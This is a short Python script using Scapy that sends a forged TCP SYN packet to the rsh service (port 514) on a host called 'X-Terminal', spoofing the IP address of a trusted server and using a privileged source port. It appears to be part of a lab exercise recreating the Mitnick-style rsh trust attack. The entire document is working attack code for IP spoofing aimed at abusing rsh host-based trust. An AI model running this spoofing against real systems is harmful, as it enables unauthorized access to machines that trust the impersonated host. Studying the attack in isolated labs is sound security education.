#!/usr/bin/python3
from scapy.all import *

# IPs and ports
x_ip = "10.0.2.5"     # X-Terminal IP
x_port = 514          # rshd port on X-Terminal
srv_ip = "10.0.2.6"   # Trusted server IP (spoofed source)
srv_port = 1023       # Source port (must be ≤ 1023 for rsh to accept)

# TCP sequence number (can be random, here set manually)
init_seq = 0x1000

# Construct and send the spoofed SYN packet
ip = IP(src=srv_ip, dst=x_ip)
tcp = TCP(sport=srv_port, dport=x_port, flags='S', seq=init_seq)

pkt = ip / tcp

send(pkt, verbose=1)
